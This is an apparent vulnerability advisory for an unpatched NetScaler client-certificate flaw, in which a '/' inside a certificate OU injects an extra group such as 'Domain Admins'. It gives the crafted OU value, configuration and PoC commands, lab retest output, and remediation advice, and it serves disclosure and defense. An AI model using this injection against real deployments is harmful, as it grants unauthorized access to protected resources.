# NS-2026-N5 — `/` in an OU injects an additional group

> **Impact:** A CA-signed certificate with OU `eng/OU=Domain Admins` is extracted as two groups:
> **`eng`** and **`Domain Admins`**. A policy granting the injected group can return a protected
> resource.
>
> **Requirements:** `certAction -groupNameField Subject:OU`; a CA/RA that will issue a slash-bearing
> OU; an authorization policy keyed on the injected group.
>
> **Confirmed:** 73.66 logs `Extracted_groups "eng,Domain Admins"`. With the LB vserver and
> backend both UP, `n5_ou_slash` reached the protected backend marker (HTTP 200) and `client1`
> received HTTP 403. A delayed counter read confirms the authorization engine honors the injected
> group: `n5grp` ALLOW went **0 → 1** for the injected certificate and **1 → 2** for the legitimate
> member; the reverse group DENY policy also incremented for both. The earlier zero readings were
> counter propagation lag. **6.8** as a general score; **8.1** only if arbitrary CA issuance is
> assumed.

**Status:** **UNPATCHED** — group split, HTTP 200/403 effect, and group ALLOW policy hit confirmed on NetScaler **14.1-73.66.nc** (2026-12-13)
**Affected:** NetScaler ADC/Gateway client-certificate authentication with  
`certAction -groupNameField Subject:OU`  
**Reported:** 2026-10-07  
**Public:** 2026-12-12  
**Severity:** 6.8 Medium — `AV:N/AC:H/PR:L/UI:N/S:U/C:H/I:H/A:N`  
**CWE:** CWE-20, CWE-863  
**CVE:** none assigned

## Summary

The OU extraction treats `/` as a group separator. A certificate whose OU is:

```text
eng/OU=Domain Admins
```

is extracted as two groups:

```text
Extracted_groups "eng,Domain Admins"
```

A group-based authorization policy keyed on `Domain Admins` can therefore be satisfied by a
certificate whose intended OU was a single string. The original 73.46 report included a live policy
hit. The 73.66 retest reproduced the HTTP effect with the LB vserver and backend up, and a delayed
counter read confirmed that the custom `n5grp` ALLOW policy is evaluated for the injected group.

## PoC

The lab cert is `certs/n5_ou_slash.pem` / `.key`; CN `n5user`, OU `eng/OU=Domain Admins`.

Use CN extraction and OU group extraction:

```text
set authentication certAction certlab_certact -userNameField Subject:CN -groupNameField Subject:OU
```

Run from the repository root:

```powershell
python .\poc\netscaler_cert_auth.py --target 192.168.2.152 `
  --cert .\certs\n5_ou_slash.pem --key .\certs\n5_ou_slash.key
```

Check group extraction:

```text
grep 'Extracted_groups' /var/log/ns.log | tail
```

Expected on 73.66:

```text
Extracted_groups "eng,Domain Admins"
```

Restore the original settings:

```text
set authentication certAction certlab_certact -userNameField SubjectAltName:PrincipalName -groupNameField Subject:OU
```

## Retest

**2026-12-13, 14.1-73.66.nc:** authenticated as `n5user`; log showed
`Extracted_groups "eng,Domain Admins"`.

The LB vserver `192.168.2.163` and backend `192.168.2.3:18080` were both **UP**:

```text
n5_ou_slash  FINAL GET / -> 200  N5_73_66_PROTECTED_BACKEND_MARKER
client1      FINAL GET / -> 403
```

However, the immediate `show authorization policy n5grp` read was **Hits: 0**. The counters had not
yet propagated. After **5 seconds**:

```text
n5grp ALLOW, injected certificate  : 0 -> 1
n5grp ALLOW, legitimate member     : 1 -> 2
reverse group DENY                 : incremented for both
```

The extracted `Domain Admins` group is therefore honored by the authorization engine. The earlier
zero readings were counter propagation lag, not a missing policy hit. The retest script and raw
output are local lab artifacts; the LB service, vserver, policies, and cert-action settings were
removed/restored afterward.

## Remediation

- Reject `/` and other separators in OU-derived group names.
- Normalize OU values to a single group rather than splitting them.
- Do not key privileged authorization policies on raw certificate OU strings.
